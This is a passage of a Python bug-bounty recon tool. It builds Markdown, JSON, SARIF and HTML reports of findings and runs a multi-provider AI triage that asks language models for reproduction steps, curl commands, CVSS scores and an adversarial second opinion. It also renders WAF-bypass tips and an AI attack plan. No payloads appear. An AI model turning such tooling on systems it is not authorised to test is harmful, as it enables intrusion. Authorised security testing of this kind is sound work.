            lines += ["", f"**Report verdict:** {VERDICT_LABEL.get(exp['verdict'],'')}  ",
                      f"**Impact:** {exp['impact']}  ", "**Exploitation / PoC:**"]
            lines += [f"{n}. {s}" for n, s in enumerate(exp["steps"], 1)]
            if f.get("poc_file"):
                lines.append(f"\n> 📎 PoC file generated: `{f['poc_file']}`")
        if f.get("remediation"): lines.append(f"**Remediation:** {f['remediation']}")
        fw = f.get("framework") or {}
        fwp = [v for v in [fw.get("mitre"), fw.get("owasp"), fw.get("wstg")] if v and v != "—"]
        if fwp: lines.append(f"**Framework:** {' · '.join(fwp)}")
        lines += [""]

    lines += ["## Passed Checks","","```"] + result.passed[:80] + ["```","",
              "---",f"*bounty_recon.py v{VERSION} — read-only passive scanner — use on authorised targets only*"]
    out_path.write_text("\n".join(lines), encoding="utf-8")

def generate_json(result: ScanResult, out_path: Path):
    out_path.write_text(json.dumps(asdict(result), indent=2, ensure_ascii=False), encoding="utf-8")

# SARIF severity → level mapping (code-scanning ingestion).
_SARIF_LEVEL = {"Critical": "error", "High": "error",
                "Medium": "warning", "Low": "note", "Info": "note"}

def build_sarif(result: ScanResult) -> dict:
    """Build a SARIF 2.1.0 log from a ScanResult (pure; no I/O)."""
    rules, rule_index = [], {}
    results = []
    for f in result.findings:
        sev = f.get("severity", "Info")
        title = f.get("title") or f.get("header") or f.get("detail") or f.get("category", "finding")
        category = f.get("category", "general") or "general"
        rule_id = category
        if rule_id not in rule_index:
            rule_index[rule_id] = len(rules)
            rules.append({
                "id": rule_id,
                "name": "".join(w.capitalize() for w in re.split(r"[^A-Za-z0-9]+", rule_id) if w) or "Finding",
                "shortDescription": {"text": f"bounty_recon {category} findings"},
                "defaultConfiguration": {"level": _SARIF_LEVEL.get(sev, "note")},
            })
        message = title
        detail = f.get("detail") or f.get("evidence")
        if detail:
            message = f"{title} — {detail}"
        res = {
            "ruleId": rule_id,
            "ruleIndex": rule_index[rule_id],
            "level": _SARIF_LEVEL.get(sev, "note"),
            "message": {"text": message},
            "properties": {"severity": sev, "category": category,
                           "remediation": f.get("remediation", "")},
        }
        url = f.get("url") or f.get("host")
        if url:
            res["locations"] = [{"physicalLocation":
                                 {"artifactLocation": {"uri": url}}}]
        results.append(res)
    return {
        "$schema": "https://json.schemastore.org/sarif-2.1.0.json",
        "version": "2.1.0",
        "runs": [{
            "tool": {"driver": {
                "name": "bounty_recon.py",
                "version": VERSION,
                "informationUri": "https://github.com/ikatsento/bugbounty",
                "rules": rules,
            }},
            "results": results,
        }],
    }

def generate_sarif(result: ScanResult, out_path: Path):
    out_path.write_text(json.dumps(build_sarif(result), indent=2, ensure_ascii=False),
                        encoding="utf-8")

def dedup_findings(findings: list) -> list:
    """Collapse exact-duplicate findings (same severity+category+title+url)."""
    seen, out = set(), []
    for f in findings:
        key = (f.get("severity",""), f.get("category",""),
               f.get("title") or f.get("detail") or f.get("header",""),
               f.get("url") or f.get("host",""))
        if key in seen:
            continue
        seen.add(key)
        out.append(f)
    return out

def generate_html(result: ScanResult, out_path: Path):
    """Self-contained, interactive HTML dashboard (no external assets).

    Severity donut, stat tiles, live filter/search, collapsible finding cards
    with copy buttons, and recon sections (subdomains / hosts / tech / params /
    WAF / AI attack plan). Pure inline CSS + vanilla JS — opens anywhere offline.
    """
    import html as _html
    import json as _json

    C = {"Critical": "#ff4d6d", "High": "#ff8c42", "Medium": "#ffd23f",
         "Low": "#4da6ff", "Info": "#8b95a7"}

    def esc(x):
        return _html.escape(str(x if x is not None else ""))

    sev_counts = {s: 0 for s in ["Critical", "High", "Medium", "Low", "Info"]}
    for f in result.findings:
        s = f.get("severity", "Info")
        sev_counts[s] = sev_counts.get(s, 0) + 1
    total = len(result.findings)
    actionable = sev_counts["Critical"] + sev_counts["High"] + sev_counts["Medium"]

    sorted_f = sorted(result.findings,
                      key=lambda f: SEV_ORDER.get(f.get("severity", "Info"), 4))

    # ── severity donut (inline SVG, conic via stroke-dasharray) ──────────────
    R, CIRC = 54, 2 * 3.14159265 * 54
    donut_segs, offset = [], 0.0
    for s in ["Critical", "High", "Medium", "Low", "Info"]:
        n = sev_counts[s]
        if n == 0 or total == 0:
            continue
        frac = n / total
        seg = frac * CIRC
        donut_segs.append(
            f'<circle r="{R}" cx="80" cy="80" fill="none" stroke="{C[s]}" '
            f'stroke-width="22" stroke-dasharray="{seg:.2f} {CIRC - seg:.2f}" '
            f'stroke-dashoffset="{-offset:.2f}" transform="rotate(-90 80 80)">'
            f'<title>{s}: {n}</title></circle>')
        offset += seg
    donut = (f'<svg viewBox="0 0 160 160" width="160" height="160" class="donut">'
             f'<circle r="{R}" cx="80" cy="80" fill="none" stroke="#242a36" stroke-width="22"/>'
             f'{"".join(donut_segs)}'
             f'<text x="80" y="74" text-anchor="middle" class="donut-num">{total}</text>'
             f'<text x="80" y="94" text-anchor="middle" class="donut-lab">findings</text>'
             f'</svg>')

    legend = "".join(
        f'<button class="leg" data-sev="{s}"><span class="dot" style="background:{C[s]}"></span>'
        f'{s}<b>{sev_counts[s]}</b></button>'
        for s in ["Critical", "High", "Medium", "Low", "Info"])

    # ── stat tiles ───────────────────────────────────────────────────────────
    def tile(num, lab, accent="#6ea8fe"):
        return (f'<div class="tile"><div class="tile-n" style="color:{accent}">{num}</div>'
                f'<div class="tile-l">{esc(lab)}</div></div>')
    tiles = "".join([
        tile(len(result.subdomains), "Subdomains", "#6ea8fe"),
        tile(len(result.live_hosts), "Live hosts", "#4dd4ac"),
        tile(actionable, "Actionable", "#ff8c42"),
        tile(len(result.parameters), "Params mined", "#c792ea"),
        tile(len(result.passed), "Checks passed", "#4dd4ac"),
    ])

    # ── finding cards ─────────────────────────────────────────────────────────
    cards = []
    for i, f in enumerate(sorted_f, 1):
        sev = f.get("severity", "Info")
        title = f.get("title") or f.get("detail") or f.get("header", "") or "Finding"
        url = f.get("url") or f.get("host", "")
        ev = f.get("evidence") or f.get("snippet") or f.get("detail", "")
        cmd = f.get("command", "")
        rem = f.get("remediation", "")
        cat = f.get("category", "") or f.get("type", "")
        exp = f.get("exploit") or {}
        blob = esc(" ".join(str(x) for x in [title, url, ev, cat, sev]).lower())

        exp_html = ""
        if exp:
            steps = "".join(f"<li>{esc(s)}</li>" for s in exp.get("steps", []))
            pocf = (f'<div class="kv">📎 PoC file <code>{esc(f.get("poc_file",""))}</code></div>'
                    if f.get("poc_file") else "")
            exp_html = (
                f'<div class="exp"><span class="verdict">'
                f'{esc(VERDICT_LABEL.get(exp.get("verdict",""),""))}</span> '
                f'{esc(exp.get("impact",""))}'
                f'{f"<ol>{steps}</ol>" if steps else ""}{pocf}</div>')

        fw = f.get("framework") or {}
        fw_tags = "".join(f'<span class="fw">{esc(v)}</span>'
                          for v in [fw.get("mitre"), fw.get("owasp"), fw.get("wstg")]
                          if v and v != "—")
        body = "".join([
            f'<div class="target">{esc(url)}'
            f'<button class="copy" data-copy="{esc(url)}">copy</button></div>' if url else "",
            f'<pre class="ev">{esc(ev[:800])}</pre>' if ev else "",
            (f'<div class="code"><pre>{esc(cmd)}</pre>'
             f'<button class="copy" data-copy="{esc(cmd)}">copy</button></div>') if cmd else "",
            exp_html,
            f'<div class="kv"><b>Fix</b> {esc(rem)}</div>' if rem else "",
            f'<div class="fwrow">{fw_tags}</div>' if fw_tags else "",
        ])

        cards.append(
            f'<details class="card" data-sev="{esc(sev)}" data-blob="{blob}" open>'
            f'<summary><span class="pill" style="background:{C.get(sev,"#888")}">{esc(sev)}</span>'
            f'<span class="ctitle">{esc(title)}</span>'
            f'{f"<span class=cat>{esc(cat)}</span>" if cat else ""}'
            f'<span class="idx">#{i}</span></summary>'
            f'<div class="cbody">{body}</div></details>')

    # ── recon sections (collapsible) ───────────────────────────────────────────
    sections = []

    if result.waf_detected:
        rows = []
        for host, waf in result.waf_detected.items():
            if waf.get("vendor"):
                tips = "".join(f"<li>{esc(t)}</li>" for t in waf.get("bypass_tips", [])[:3])
                rows.append(f'<div class="kv"><code>{esc(host)}</code> → '
                            f'<b>{esc(waf["vendor"])}</b> '
                            f'<span class="muted">(conf {esc(waf.get("confidence",""))})</span>'
                            f'{f"<ul>{tips}</ul>" if tips else ""}</div>')
        if rows:
            sections.append(("🛡️ WAF detection", "".join(rows)))

    if result.live_hosts:
        rows = ['<table><tr><th>URL</th><th>Status</th><th>Server</th></tr>']
        for h in result.live_hosts:
            rows.append(f'<tr><td><a href="{esc(h["url"])}" target="_blank" rel="noopener">'
                        f'{esc(h["url"])}</a></td><td>{esc(h.get("status","?"))}</td>'
                        f'<td><code>{esc(h.get("server","?"))}</code></td></tr>')
        rows.append("</table>")
        sections.append((f"🌐 Live hosts ({len(result.live_hosts)})", "".join(rows)))

    if result.technologies:
        rows = []
        for host, techs in result.technologies.items():
            chips = "".join(f'<span class="tech">{esc(t)}</span>' for t in techs)
            rows.append(f'<div class="kv"><code>{esc(host)}</code> {chips}</div>')
        sections.append(("🧬 Technologies", "".join(rows)))

    if result.subdomains:
        shown = result.subdomains[:300]
        chips = "".join(f'<span class="sub">{esc(s)}</span>' for s in shown)
        extra = (f'<div class="muted">… and {len(result.subdomains)-300} more</div>'
                 if len(result.subdomains) > 300 else "")
        sections.append((f"🔎 Subdomains ({len(result.subdomains)})",
                         f'<div class="subwrap">{chips}</div>{extra}'))

    if result.parameters:
        params = " ".join(result.parameters[:200])
        sections.append((f"🧩 Mined parameters ({len(result.parameters)})",
                         f'<div class="code"><pre>{esc(params)}</pre>'
                         f'<button class="copy" data-copy="{esc(params)}">copy</button></div>'
                         f'<div class="muted">Feed to ffuf / Arjun / param-miner as a wordlist.</div>'))

    if result.ai_plan:
        sections.append(("🤖 AI attack plan",
                         f'<pre class="plan">{esc(result.ai_plan)}</pre>'))

    if result.ai_analysis:
        sections.append(("🧠 AI deep analysis — gaps & final review",
                         f'<pre class="plan">{esc(result.ai_analysis)}</pre>'))

    sections_html = "".join(
        f'<details class="sec"><summary>{t}</summary><div class="secbody">{h}</div></details>'
        for t, h in sections)

    findings_html = ("".join(cards) if cards
                     else '<div class="empty">✅ No findings surfaced in this run.</div>')

    doc = f"""<!doctype html><html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Recon · {esc(result.target)}</title>
<style>
*{{box-sizing:border-box}}
:root{{
  --bg:#0b0e14; --bg2:#121722; --card:#151b27; --line:#232c3d; --ink:#e7ecf3;
  --mut:#8b95a7; --accent:#6ea8fe; --mono:ui-monospace,SFMono-Regular,Menlo,monospace;
}}
@media(prefers-color-scheme:light){{:root{{
  --bg:#f4f6fb; --bg2:#fff; --card:#fff; --line:#e3e8f0; --ink:#1b2230; --mut:#5b667a;
}}}}
html{{scroll-behavior:smooth}}
body{{margin:0;font:15px/1.6 -apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,sans-serif;
  background:var(--bg);color:var(--ink);-webkit-font-smoothing:antialiased}}
a{{color:var(--accent);text-decoration:none}}a:hover{{text-decoration:underline}}
.wrap{{max-width:1120px;margin:0 auto;padding:0 20px}}
header{{background:linear-gradient(135deg,#1a2234,#0b0e14);border-bottom:1px solid var(--line);
  padding:30px 0 26px}}
@media(prefers-color-scheme:light){{header{{background:linear-gradient(135deg,#eaf0fb,#fff)}}}}
.brand{{font-size:12px;letter-spacing:.14em;text-transform:uppercase;color:var(--accent);font-weight:700}}
h1{{margin:6px 0 4px;font-size:27px;letter-spacing:-.02em;word-break:break-all}}
.meta{{color:var(--mut);font-size:13px}}
.hero{{display:flex;gap:28px;align-items:center;flex-wrap:wrap;margin-top:22px}}
.donut-num{{fill:var(--ink);font:700 30px var(--mono)}}
.donut-lab{{fill:var(--mut);font:11px sans-serif;letter-spacing:.08em}}
.legend{{display:flex;flex-direction:column;gap:6px}}
.leg{{display:flex;align-items:center;gap:9px;background:none;border:1px solid transparent;
  color:var(--ink);font:inherit;font-size:13.5px;padding:3px 10px;border-radius:8px;cursor:pointer;
  width:180px;text-align:left;transition:.15s}}
.leg:hover{{background:var(--card)}}
.leg.off{{opacity:.32}}
.leg .dot{{width:11px;height:11px;border-radius:3px;flex:none}}
.leg b{{margin-left:auto;font-variant-numeric:tabular-nums}}
.tiles{{display:grid;grid-template-columns:repeat(auto-fit,minmax(120px,1fr));gap:12px;flex:1;min-width:280px}}
.tile{{background:var(--card);border:1px solid var(--line);border-radius:12px;padding:14px 16px}}
.tile-n{{font:700 25px var(--mono)}}
.tile-l{{color:var(--mut);font-size:12.5px;margin-top:2px}}
.toolbar{{position:sticky;top:0;z-index:5;display:flex;gap:10px;flex-wrap:wrap;align-items:center;
  background:var(--bg2);border:1px solid var(--line);border-radius:12px;padding:10px 12px;margin:22px 0 14px}}
.search{{flex:1;min-width:200px;background:var(--bg);border:1px solid var(--line);color:var(--ink);
  border-radius:8px;padding:8px 12px;font:inherit}}
.search:focus{{outline:2px solid var(--accent);outline-offset:-1px}}
.btn{{background:var(--card);border:1px solid var(--line);color:var(--ink);border-radius:8px;
  padding:8px 12px;cursor:pointer;font:inherit;font-size:13px}}
.btn:hover{{border-color:var(--accent)}}
.count{{color:var(--mut);font-size:13px;margin-left:auto}}
.card{{background:var(--card);border:1px solid var(--line);border-left:4px solid #888;
  border-radius:10px;margin:10px 0;overflow:hidden}}
.card[data-sev=Critical]{{border-left-color:{C['Critical']}}}
.card[data-sev=High]{{border-left-color:{C['High']}}}
.card[data-sev=Medium]{{border-left-color:{C['Medium']}}}
.card[data-sev=Low]{{border-left-color:{C['Low']}}}
.card[data-sev=Info]{{border-left-color:{C['Info']}}}
.card.hide{{display:none}}
summary{{list-style:none;cursor:pointer;display:flex;gap:10px;align-items:center;padding:13px 16px;
  user-select:none}}
summary::-webkit-details-marker{{display:none}}
.pill{{color:#0b0e14;border-radius:5px;padding:2px 9px;font-size:11px;font-weight:800;flex:none;
  text-transform:uppercase;letter-spacing:.04em}}
.ctitle{{font-weight:600;font-size:15.5px}}
.cat{{color:var(--mut);font-size:11.5px;border:1px solid var(--line);border-radius:20px;padding:1px 9px}}
.idx{{margin-left:auto;color:var(--mut);font:12px var(--mono)}}
.cbody{{padding:0 16px 16px;border-top:1px solid var(--line)}}
.target{{color:var(--accent);font:13px var(--mono);word-break:break-all;margin:12px 0 4px;
  display:flex;gap:8px;align-items:center}}
pre{{background:var(--bg);border:1px solid var(--line);border-radius:8px;padding:11px 13px;
  overflow:auto;font:12.5px var(--mono);white-space:pre-wrap;word-break:break-word;margin:8px 0}}
.code{{position:relative}}.code pre{{color:#9ae6b4}}
.copy{{background:var(--bg2);border:1px solid var(--line);color:var(--mut);border-radius:6px;
  padding:2px 9px;font-size:11px;cursor:pointer;flex:none}}
.code .copy{{position:absolute;top:14px;right:8px}}
.copy:hover{{color:var(--ink);border-color:var(--accent)}}
.exp{{margin:10px 0;padding:11px 13px;border-left:3px solid {C['Critical']};
  background:rgba(255,77,109,.07);border-radius:8px;font-size:13.5px}}
.verdict{{font-weight:700;color:{C['High']}}}
.exp ol{{margin:7px 0 0;padding-left:20px}}.exp li{{margin:3px 0}}
.kv{{margin:8px 0;font-size:13.5px;color:var(--ink)}}.kv b{{color:var(--mut);margin-right:6px}}
.fwrow{{margin-top:10px;display:flex;gap:6px;flex-wrap:wrap}}
.fw{{font:11px var(--mono);color:var(--mut);background:var(--bg);border:1px solid var(--line);
  border-radius:6px;padding:2px 8px}}
.kv code,.kv ul{{font-size:12.5px}}
.muted{{color:var(--mut);font-size:12.5px;margin-top:6px}}
.empty{{text-align:center;color:var(--mut);padding:50px;background:var(--card);
  border:1px solid var(--line);border-radius:12px}}
h2{{font-size:15px;margin:30px 0 4px;color:var(--mut);letter-spacing:.06em;text-transform:uppercase}}
.sec{{background:var(--card);border:1px solid var(--line);border-radius:10px;margin:10px 0}}
.sec>summary{{font-weight:600}}
.secbody{{padding:4px 16px 16px;border-top:1px solid var(--line)}}
table{{width:100%;border-collapse:collapse;font-size:13px;margin-top:10px}}
th,td{{text-align:left;padding:7px 10px;border-bottom:1px solid var(--line)}}
th{{color:var(--mut);font-weight:600;font-size:12px}}
td code{{font-size:12px}}
.tech,.sub{{display:inline-block;background:var(--bg);border:1px solid var(--line);border-radius:6px;
  padding:2px 8px;margin:3px 4px 0 0;font:12px var(--mono)}}
.sub{{color:var(--mut)}}.subwrap{{margin-top:10px;max-height:340px;overflow:auto}}
.plan{{color:var(--ink);line-height:1.7}}
footer{{color:var(--mut);font-size:12px;padding:30px 0;text-align:center}}
</style></head><body>
<header><div class="wrap">
  <div class="brand">Bug Bounty Recon</div>
  <h1>{esc(result.target)}</h1>
  <div class="meta">Generated {esc(result.timestamp)} · bounty_recon.py v{VERSION} ·
    {total} findings · {len(result.subdomains)} subdomains · {len(result.live_hosts)} live hosts</div>
  <div class="hero">
    {donut}
    <div class="legend">{legend}</div>
    <div class="tiles">{tiles}</div>
  </div>
</div></header>
<div class="wrap">
  <div class="toolbar">
    <input class="search" id="q" placeholder="🔍 Filter findings by text, host, category…" autocomplete="off">
    <button class="btn" id="exp">Expand all</button>
    <button class="btn" id="col">Collapse all</button>
    <span class="count" id="cnt"></span>
  </div>
  <h2>Findings</h2>
  <div id="findings">{findings_html}</div>
  {f'<h2>Recon detail</h2>{sections_html}' if sections_html else ''}
</div>
<footer>Read-only unless run with an active profile · authorised targets only · bounty_recon.py v{VERSION}</footer>
<script>
const off=new Set(),q=document.getElementById('q'),cnt=document.getElementById('cnt');
const cards=[...document.querySelectorAll('.card')];
function apply(){{
  const t=q.value.trim().toLowerCase();let n=0;
  cards.forEach(c=>{{
    const okS=!off.has(c.dataset.sev);
    const okT=!t||(c.dataset.blob||'').includes(t);
    const show=okS&&okT;c.classList.toggle('hide',!show);if(show)n++;
  }});
  cnt.textContent=n+' / '+cards.length+' shown';
}}
document.querySelectorAll('.leg').forEach(b=>b.addEventListener('click',()=>{{
  const s=b.dataset.sev;off.has(s)?off.delete(s):off.add(s);b.classList.toggle('off');apply();
}}));
q.addEventListener('input',apply);
document.getElementById('exp').onclick=()=>cards.forEach(c=>!c.classList.contains('hide')&&(c.open=true));
document.getElementById('col').onclick=()=>cards.forEach(c=>c.open=false);
document.addEventListener('click',e=>{{
  const b=e.target.closest('.copy');if(!b)return;e.preventDefault();
  navigator.clipboard.writeText(b.dataset.copy).then(()=>{{
    const o=b.textContent;b.textContent='✓ copied';setTimeout(()=>b.textContent=o,1200);
  }});
}});
apply();
</script>
</body></html>"""
    out_path.write_text(doc, encoding="utf-8")

def print_finding(f: dict):
    sev = f.get("severity","Info"); em = SEV_EMOJI.get(sev,"⚪")
    t   = f.get("title") or f.get("detail") or f.get("header","")
    url = f.get("url") or f.get("host","")
    ev  = (f.get("evidence") or f.get("snippet") or "")[:100]
    exp = f.get("exploit") or {}
    vlabel = VERDICT_LABEL.get(exp.get("verdict",""), "")
    # Show the "how to verify / exploit" steps in the terminal for anything worth
    # chasing (confirmed or needs-manual-proof). Skip the rejected 'no' verdicts.
    steps = exp.get("steps", []) if exp.get("verdict") in ("yes", "manual") else []
    fw = f.get("framework") or {}
    fw_line = ""
    if fw and (fw.get("mitre","—") != "—" or fw.get("owasp","—") != "—"):
        parts = [p for p in [fw.get("mitre"), fw.get("owasp"), fw.get("wstg")] if p and p != "—"]
        fw_line = " · ".join(parts)
    if HAS_RICH:
        console.print(f"  {em} [bold]{sev}[/bold] {t}")
        if url: console.print(f"     [cyan]{url}[/cyan]")
        if ev:  console.print(f"     [green]{ev}[/green]")
        if vlabel: console.print(f"     [magenta]{vlabel}[/magenta] — {exp.get('impact','')}")
        if fw_line: console.print(f"     [dim]🗺  {fw_line}[/dim]")
        for s in steps[:4]:
            console.print(f"     [yellow]↳[/yellow] {s}")
    else:
        print(f"  {em} [{sev}] {t}")
        if url: print(f"     {url}")
        if ev:  print(f"     {ev}")
        if vlabel: print(f"     {vlabel} — {exp.get('impact','')}")
        if fw_line: print(f"     🗺  {fw_line}")
        for s in steps[:4]:
            print(f"     ↳ {s}")

# ══════════════════════════════════════════════════════════════════════════════
#  AI TRIAGE  (folded in from the former claude_hunter.py + artemis_triage.py)
#  Multi-provider 3-phase triage that runs directly on in-memory findings — no
#  fragile report re-parsing. Providers: Ollama (local/free), Groq, Anthropic.
# ══════════════════════════════════════════════════════════════════════════════
AI_TRIAGE_SYSTEM = (
    "You are a senior bug-bounty triage analyst. Be concise, specific and decisive. "
    "Judge exploitability and real-world impact, not theory. Output ONLY the JSON asked for."
)

# v5.9 — cross-model adversarial verification (the "prove, don't dispatch" gate).
# A SECOND, DIFFERENT model re-judges every CONFIRMED High/Critical finding and
# actively tries to disprove it. Shared-failure-mode risk drops when the verifier
# is a genuinely different model than the triager.
AI_VERIFY_SYSTEM = (
    "You are an adversarial senior reviewer on a bug-bounty team. A colleague — a "
    "DIFFERENT AI model — has judged a finding CONFIRMED. Your ONLY job is to try to "
    "DISPROVE it: argue it is a false positive, out of scope, unreproducible, or "
    "over-rated. Trust nothing you cannot see in the evidence. Consider mundane "
    "explanations first: normal same-origin behaviour, a public/health endpoint, a "
    "WAF block page, self-XSS, a non-exploitable reflection, a version banner without "
    "a proven exploit. If — after genuinely trying to break it — the finding still "
    "stands, say UPHELD. Output ONLY the JSON asked for."
)

def _ai_http_json(url: str, payload: dict, headers: dict, timeout: int = 60):
    import urllib.request as ur
    req = ur.Request(url, data=json.dumps(payload).encode(),
                     headers={"Content-Type": "application/json", **headers}, method="POST")
    with ur.urlopen(req, timeout=timeout) as r:
        return json.loads(r.read())

def ai_ask(prompt: str, provider: str, model: str, system: str = "", max_tokens: int = 2000) -> str:
    try:
        if provider == "ollama":
            msgs = ([{"role":"system","content":system}] if system else []) + [{"role":"user","content":prompt}]
            data = _ai_http_json("http://localhost:11434/api/chat",
                                 {"model":model,"messages":msgs,"stream":False,
                                  "options":{"temperature":0.2,"num_predict":max_tokens}}, {}, 180)
            return data.get("message",{}).get("content","")
        if provider == "groq":
            msgs = ([{"role":"system","content":system}] if system else []) + [{"role":"user","content":prompt}]
            data = _ai_http_json("https://api.groq.com/openai/v1/chat/completions",
                                 {"model":model,"messages":msgs,"max_tokens":max_tokens,"temperature":0.2},
                                 {"Authorization": f"Bearer {os.environ.get('GROQ_API_KEY','')}"}, 90)
            return data["choices"][0]["message"]["content"]
        if provider == "anthropic":
            import anthropic
            client = anthropic.Anthropic()
            msg = client.messages.create(model=model, max_tokens=max_tokens, system=system,
                                         messages=[{"role":"user","content":prompt}])
            return msg.content[0].text
    except Exception as e:
        return f"[ERROR] {provider}: {e}"
    return "[ERROR] no provider"

def ai_detect_provider() -> tuple:
    """Auto-pick: local Ollama → Groq → Anthropic. Returns (provider, model)."""
    try:
        import urllib.request as ur
        with ur.urlopen(ur.Request("http://localhost:11434/api/tags"), timeout=3) as r:
            models = [m["name"] for m in json.loads(r.read()).get("models",[])]
            if models:
                for pref in ["llama3.2","llama3.1","qwen2.5","mistral","gemma2"]:
                    for m in models:
                        if pref in m.lower(): return "ollama", m
                return "ollama", models[0]
    except Exception:
        pass
    if os.environ.get("GROQ_API_KEY"):      return "groq", "llama-3.3-70b-versatile"
    if os.environ.get("ANTHROPIC_API_KEY"): return "anthropic", os.environ.get("ANTHROPIC_MODEL","claude-sonnet-5-5")
    return "none", ""

def ai_parse_json(text: str) -> dict:
    text = re.sub(r'^```(?:json)?\s*\n?', '', text.strip())
    text = re.sub(r'\n?```\s*$', '', text.strip())
    try:
        return json.loads(text)
    except Exception:
        pass
    start = text.find('{')
    if start != -1:
        depth = 0
        for i, ch in enumerate(text[start:], start):
            if ch == '{': depth += 1
            elif ch == '}':
                depth -= 1
                if depth == 0:
                    try: return json.loads(text[start:i+1])
                    except Exception: break
    return {"_raw": text[:400]}

def ai_triage_finding(f: dict, provider: str, model: str) -> dict:
    """3-phase triage (review → validation → severity) on one finding dict."""
    title = f.get("title") or f.get("detail") or "Finding"
    base = (f"Title: {title}\nURL: {f.get('url') or f.get('host','')}\n"
            f"Severity(reported): {f.get('severity','?')}\nCategory: {f.get('category','?')}\n"
            f"Evidence: {(f.get('evidence') or f.get('snippet') or f.get('detail',''))[:400]}")

    p1 = ai_parse_json(ai_ask(
        f"""## PHASE 1 — INITIAL REVIEW\n{base}\n
Decide if this is worth validating. Is the evidence specific? Real vuln or false positive? Realistic impact?
Return JSON: {{"decision":"PROCEED|REJECT","reasoning":"2-3 sentences","risk":"what an attacker gains","validation_plan":"how to confirm"}}""",
        provider, model, AI_TRIAGE_SYSTEM))

    out = {"title": title, "url": f.get("url") or f.get("host",""),
           "category": f.get("category",""), "reported_severity": f.get("severity","?"),
           "decision": p1.get("decision","?"), "reasoning": p1.get("reasoning","")}

    if str(p1.get("decision","")).upper() == "REJECT":
        out["decision"] = "REJECTED"
        return out

    p3 = ai_parse_json(ai_ask(
        f"""## PHASE 2+3 — VALIDATION & SEVERITY\n{base}\nValidation plan: {p1.get('validation_plan','')}\n
Write copy-paste reproduction and assess final severity using CVSS 3.1.
Return JSON: {{"reproduced":true|false,"confidence":0-100,"repro_steps":["..."],"commands":["curl ..."],
"severity":"Critical|High|Medium|Low","cvss_score":0.0-10.0,"cvss_vector":"AV:.../...",
"report_title":"...","summary":"2-3 sentences","business_impact":"...","remediation":"...","bounty_estimate":"$X-$Y"}}""",
        provider, model, AI_TRIAGE_SYSTEM))

    try: conf = int(str(p3.get("confidence",0)).replace("%",""))
    except Exception: conf = 0
    out["decision"] = "CONFIRMED" if (p3.get("reproduced") or conf >= 40) else "LIKELY_FP"
    out["confidence"] = conf
    out["final_severity"] = p3.get("severity", f.get("severity","?"))
    try: out["cvss"] = float(str(p3.get("cvss_score",0)).split()[0])
    except Exception: out["cvss"] = 0.0
    for k in ("cvss_vector","report_title","summary","business_impact","remediation","bounty_estimate"):
        out[k] = p3.get(k,"")
    out["repro_steps"] = p3.get("repro_steps",[]) or []
    out["commands"] = p3.get("commands",[]) or []
    return out

def ai_second_opinion(primary_provider: str, primary_model: str) -> tuple:
    """Pick a DIFFERENT model for adversarial verification.

    Prefers a different PROVIDER (true cross-model); falls back to a different model
    on the same provider. Returns ('','') when no distinct model is available, in
    which case verification is silently skipped (never blocks triage)."""
    avail = []  # ordered (provider, model) candidates actually usable right now
    try:
        import urllib.request as ur
        with ur.urlopen(ur.Request("http://localhost:11434/api/tags"), timeout=3) as r:
            for m in (x.get("name") for x in json.loads(r.read()).get("models", [])):
                if m:
                    avail.append(("ollama", m))
    except Exception:
        pass
    if os.environ.get("GROQ_API_KEY"):
        avail += [("groq", "llama-3.3-70b-versatile"), ("groq", "llama-3.1-8b-instant")]
    if os.environ.get("ANTHROPIC_API_KEY"):
        vmodel = os.environ.get("ANTHROPIC_VERIFY_MODEL", "claude-opus-4-8")
        avail += [("anthropic", vmodel), ("anthropic", "claude-sonnet-5-5")]
    # 1) a different provider is the strongest check (no shared failure mode)
    for p, m in avail:
        if p != primary_provider:
            return p, m
    # 2) otherwise a different model on the same provider
    for p, m in avail:
        if p == primary_provider and m != primary_model:
            return p, m
    return "", ""


def ai_adversarial_verify(f: dict, triage: dict, provider: str, model: str) -> dict:
    """Second-model adversarial re-judge of ONE confirmed finding. Returns the raw
    verdict JSON (verdict / reasoning / corrected_severity / confidence)."""
    base = (f"Title: {triage.get('report_title') or triage.get('title','')}\n"
            f"URL: {triage.get('url','')}\nCategory: {triage.get('category','')}\n"
            f"Claimed severity: {triage.get('final_severity','?')} "
            f"(CVSS {triage.get('cvss',0)})\n"
            f"First-model confidence: {triage.get('confidence','?')}\n"
            f"Evidence: {(f.get('evidence') or f.get('snippet') or f.get('detail',''))[:500]}\n"
            f"Repro claimed: {' | '.join(str(s) for s in (triage.get('repro_steps') or [])[:4])}")
    return ai_parse_json(ai_ask(
        f"""## ADVERSARIAL VERIFICATION\n{base}\n
Try to DISPROVE this finding. Is the evidence actually conclusive, or could it be
normal behaviour, same-origin, a public endpoint, a WAF page, self-XSS, a harmless
reflection, or a version banner with no proven exploit? Is it realistically in scope?
Is the severity inflated vs. what the evidence proves?
Return JSON: {{"verdict":"UPHELD|OVERRATED|FALSE_POSITIVE","reasoning":"2-3 sentences",
"corrected_severity":"Critical|High|Medium|Low|Info","confidence":0-100,
"what_would_prove_it":"the one concrete step that would settle it"}}""",
        provider, model, AI_VERIFY_SYSTEM))


def run_ai_triage(findings: list, provider: str, model: str, min_sev: str = "Medium",
                  verify_provider: str = "", verify_model: str = "") -> list:
    order = {"Critical":0,"High":1,"Medium":2,"Low":3,"Info":4}
    cutoff = order.get(min_sev, 2)
    queue = [f for f in findings if order.get(f.get("severity","Info"),4) <= cutoff]
    results = []
    for i, f in enumerate(queue, 1):
        console.print(f"  [{i}/{len(queue)}] triaging: {(f.get('title') or 'finding')[:60]}"
                      if not HAS_RICH else f"  [dim][{i}/{len(queue)}][/dim] {(f.get('title') or 'finding')[:60]}")
        t = ai_triage_finding(f, provider, model)
        # ── cross-model adversarial verification ──────────────────────────────
        # Mechanical gate first: only spend a SECOND model on findings the first
        # model already CONFIRMED at High/Critical — never on rejected/low noise.
        sev = t.get("final_severity") or t.get("reported_severity") or ""
        if (verify_provider and verify_model and t.get("decision") == "CONFIRMED"
                and sev in ("Critical", "High")):
            v = ai_adversarial_verify(f, t, verify_provider, verify_model)
            verdict = str(v.get("verdict", "")).upper()
            t["verify_model"] = f"{verify_provider}/{verify_model}"
            t["verify_verdict"] = verdict or "ERROR"
            t["verify_reasoning"] = v.get("reasoning", "")
            t["verify_next_step"] = v.get("what_would_prove_it", "")
            if verdict == "FALSE_POSITIVE":
                # the two models disagree → hold it back, don't auto-submit
                t["decision"] = "DISPUTED"
            elif verdict == "OVERRATED":
                cs = v.get("corrected_severity")
                if cs:
                    t["final_severity"] = cs   # stays CONFIRMED, severity corrected
